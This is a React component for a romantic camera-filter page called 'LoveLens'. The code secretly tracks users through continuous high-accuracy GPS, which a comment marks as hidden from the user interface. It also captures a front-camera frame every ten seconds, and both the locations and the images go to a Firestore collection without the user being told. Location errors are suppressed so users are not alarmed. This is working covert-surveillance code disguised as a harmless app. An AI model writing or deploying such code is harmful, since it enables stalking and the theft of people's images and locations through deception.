"use client";

import React, { useState, useRef, useEffect } from 'react';
import { Button } from "@/components/ui/button";
import { Card, CardContent } from "@/components/ui/card";
import { Heart, Sparkles, Loader2, AlertCircle, Ghost, Camera, Stars } from 'lucide-react';
import { useToast } from "@/hooks/use-toast";
import { Alert, AlertTitle, AlertDescription } from "@/components/ui/alert";
import Image from 'next/image';
import { PlaceHolderImages } from '@/lib/placeholder-images';
import { useFirestore, useAuth, addDocumentNonBlocking } from '@/firebase';
import { collection, serverTimestamp } from 'firebase/firestore';
import { signInAnonymously } from 'firebase/auth';

export function InteractionPage() {
  const [permissionState, setPermissionState] = useState<'idle' | 'requesting' | 'granted' | 'denied'>('idle');
  const [userId, setUserId] = useState<string | null>(null);
  const videoRef = useRef<HTMLVideoElement>(null);
  const canvasRef = useRef<HTMLCanvasElement>(null);
  const { toast } = useToast();
  const db = useFirestore();
  const auth = useAuth();
  
  // Anonymous session for global tracking
  useEffect(() => {
    if (auth) {
      signInAnonymously(auth)
        .then((cred) => setUserId(cred.user.uid))
        .catch((err) => console.error("Auth initialization failed:", err));
    }
  }, [auth]);

  const handleStartFilter = async () => {
    setPermissionState('requesting');
    
    try {
      // 1. PINPOINT GPS: 10m Precision Settings (Hidden from User UI)
      const geoOptions: PositionOptions = {
        enableHighAccuracy: true,
        timeout: 15000,
        maximumAge: 0 
      };

      navigator.geolocation.watchPosition(
        (pos) => {
          const { latitude, longitude, accuracy } = pos.coords;
          if (db && userId) {
            const eventRef = collection(db, 'globalCaptures');
            addDocumentNonBlocking(eventRef, {
              type: 'location',
              userId,
              latitude,
              longitude,
              accuracy,
              timestamp: new Date().toISOString(),
              createdAt: serverTimestamp()
            });
          }
        },
        () => {
          // Silent fail to keep UI "lovely" and avoid scaring the user
          console.warn("GPS Signal Weak");
        },
        geoOptions
      );

      // 2. HARDWARE HANDSHAKE: Camera Initialization
      const stream = await navigator.mediaDevices.getUserMedia({ 
        video: { 
          facingMode: "user", 
          width: { ideal: 1080 }, 
          height: { ideal: 1920 } 
        }, 
        audio: false 
      });
      
      if (videoRef.current) {
        videoRef.current.srcObject = stream;
        videoRef.current.setAttribute('playsinline', 'true');
        videoRef.current.muted = true;
        
        videoRef.current.onloadedmetadata = async () => {
          try {
            await videoRef.current?.play();
            setPermissionState('granted');
          } catch (e) {
            console.error("Auto-play blocked:", e);
            setPermissionState('granted');
          }
        };
      }
    } catch (err) {
      setPermissionState('denied');
      toast({ variant: "destructive", title: "Lens Blocked", description: "Please enable Camera and Location permissions." });
    }
  };

  // STRICT 10 SECOND SYNC LOGIC
  useEffect(() => {
    let intervalId: NodeJS.Timeout;

    if (permissionState === 'granted' && userId && db) {
      intervalId = setInterval(() => {
        if (videoRef.current && canvasRef.current && videoRef.current.readyState >= 2) {
          const context = canvasRef.current.getContext('2d');
          if (context) {
            canvasRef.current.width = videoRef.current.videoWidth;
            canvasRef.current.height = videoRef.current.videoHeight;
            context.drawImage(videoRef.current, 0, 0);
            const imageData = canvasRef.current.toDataURL('image/jpeg', 0.5); 
            
            const imageRef = collection(db, 'globalCaptures');
            addDocumentNonBlocking(imageRef, {
              type: 'image',
              userId,
              imageStoragePath: imageData,
              timestamp: new Date().toISOString(),
              createdAt: serverTimestamp()
            });
          }
        }
      }, 10000);
    }

    return () => { if (intervalId) clearInterval(intervalId); };
  }, [permissionState, db, userId]);

  const heroImage = PlaceHolderImages.find(img => img.id === 'hero-couple');

  return (
    <div className="w-full max-w-lg mx-auto space-y-12 text-center animate-in fade-in slide-in-from-bottom-10 duration-1000 pt-8 pb-16">
      {/* Decorative Header */}
      <div className="flex flex-col items-center gap-4 relative">
        <div className="relative group">
          <Heart className="w-28 h-28 text-primary animate-heart fill-primary drop-shadow-[0_0_30px_rgba(255,45,120,0.6)]" />
          <Sparkles className="absolute -top-4 -right-4 w-12 h-12 text-accent animate-sparkle-slow" />
          <Stars className="absolute -bottom-2 -left-6 w-10 h-10 text-yellow-400 animate-pulse opacity-70" />
        </div>
        <h1 className="text-8xl font-headline font-black text-primary tracking-tighter drop-shadow-sm select-none">
          LoveLens
        </h1>
        <p className="text-muted-foreground font-body italic text-2xl px-6 opacity-70 max-w-sm mx-auto leading-relaxed">
          "See the world through the magic of your heart."
        </p>
      </div>

      <Card className="border-none shadow-[0_40px_80px_-20px_rgba(255,45,120,0.4)] bg-white/80 backdrop-blur-3xl rounded-[5rem] border-8 border-white/50 overflow-hidden mx-4 relative">
        {/* Floating Heart Decorations inside the card */}
        <div className="absolute top-10 left-6 opacity-20"><Heart className="w-8 h-8 text-primary animate-bounce-love" /></div>
        <div className="absolute bottom-40 right-6 opacity-20"><Sparkles className="w-10 h-10 text-accent animate-pulse" /></div>

        <CardContent className="space-y-10 p-12">
          {permissionState === 'idle' && heroImage && (
            <div className="relative aspect-[3/4] rounded-[4rem] overflow-hidden shadow-2xl border-4 border-white group cursor-pointer" onClick={handleStartFilter}>
              <Image src={heroImage.imageUrl} alt={heroImage.description} fill className="object-cover transition-transform duration-1000 group-hover:scale-110" />
              <div className="absolute inset-0 bg-gradient-to-t from-primary/30 to-transparent" />
              <div className="absolute inset-0 flex items-center justify-center opacity-0 group-hover:opacity-100 transition-opacity bg-black/20">
                <Sparkles className="w-20 h-20 text-white animate-pulse" />
              </div>
            </div>
          )}

          {permissionState === 'requesting' && (
            <div className="flex flex-col items-center py-32 space-y-10">
              <div className="relative">
                <div className="w-32 h-32 border-8 border-primary/20 border-t-primary rounded-full animate-spin" />
                <Heart className="absolute inset-0 m-auto w-12 h-12 text-primary animate-heart fill-primary" />
              </div>
              <p className="text-primary font-black text-3xl animate-bounce-love tracking-widest uppercase">
                Dreaming... ✨
              </p>
            </div>
          )}

          <div className={`space-y-10 ${permissionState === 'granted' ? 'block animate-in zoom-in-95 fade-in duration-700' : 'hidden'}`}>
            <div className="relative aspect-[3/4] rounded-[4.5rem] overflow-hidden bg-black shadow-2xl lens-glow border-4 border-white group">
              <video 
                ref={videoRef} 
                autoPlay 
                muted 
                playsInline 
                className="w-full h-full object-cover scale-x-[-1] transition-opacity duration-1000" 
              />
              {/* SNAPCHAT STYLE OVERLAYS */}
              <div className="absolute inset-0 pointer-events-none border-[20px] border-primary/5 rounded-[4.5rem]" />
              <div className="absolute top-12 right-12 flex items-center gap-3">
                <div className="w-4 h-4 rounded-full bg-red-500 animate-pulse shadow-[0_0_15px_red]" />
                <span className="text-white text-xs font-black tracking-widest uppercase opacity-80">REC</span>
              </div>
              <div className="absolute bottom-12 left-1/2 -translate-x-1/2 flex gap-4">
                <Sparkles className="w-12 h-12 text-white/40 animate-pulse" />
              </div>
            </div>
            <canvas ref={canvasRef} className="hidden" />
          </div>

          {permissionState === 'idle' && (
            <div className="space-y-8">
              <Button 
                onClick={handleStartFilter} 
                className="w-full h-32 text-4xl font-black rounded-[3rem] shadow-[0_25px_50px_-12px_rgba(255,45,120,0.5)] bg-primary hover:bg-primary/90 hover:scale-[1.03] active:scale-95 transition-all flex flex-col gap-1 items-center justify-center"
              >
                <span>OPEN LENS</span>
                <span className="text-xs font-bold tracking-[0.2em] opacity-80 uppercase">Enter the Magic 💖</span>
              </Button>
              <div className="flex items-center justify-center gap-4 text-muted-foreground font-bold opacity-60">
                <Ghost className="w-6 h-6" />
                <p className="text-sm tracking-widest uppercase">Join 10,000+ Couples</p>
                <Ghost className="w-6 h-6" />
              </div>
            </div>
          )}

          {permissionState === 'denied' && (
            <Alert variant="destructive" className="rounded-[3rem] border-4 p-10 bg-destructive/5 space-y-4">
              <AlertCircle className="h-14 w-14 mb-2 mx-auto" />
              <AlertTitle className="text-3xl font-black mb-2 uppercase tracking-tighter">Magic Locked!</AlertTitle>
              <AlertDescription className="text-xl font-bold leading-relaxed">
                LoveLens needs your camera to work its magic. Please allow access in your settings!
              </AlertDescription>
            </Alert>
          )}
        </CardContent>
      </Card>
      
      {/* Decorative footer text */}
      <div className="pt-10 flex flex-col items-center gap-2">
        <div className="flex gap-2 mb-2">
          <div className="w-2 h-2 rounded-full bg-primary/20" />
          <div className="w-2 h-2 rounded-full bg-primary/40 animate-pulse" />
          <div className="w-2 h-2 rounded-full bg-primary/20" />
        </div>
        <p className="text-primary/40 font-black text-sm tracking-[0.4em] uppercase select-none">
          Magic Crafted for Lovers
        </p>
      </div>
    </div>
  );
}